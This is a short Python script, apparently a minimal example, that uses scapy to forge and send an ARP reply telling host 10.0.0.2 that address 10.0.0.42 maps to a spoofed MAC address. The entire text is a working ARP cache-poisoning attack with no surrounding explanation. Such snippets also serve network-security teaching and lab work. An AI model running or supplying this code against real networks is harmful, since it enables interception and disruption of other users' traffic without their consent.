from scapy.layers.l2 import ARP
from scapy.sendrecv import send

packet = ARP(pdst="10.0.0.2", op=2, hwsrc="42:42:42:42:42:42", psrc="10.0.0.42")
send(packet)
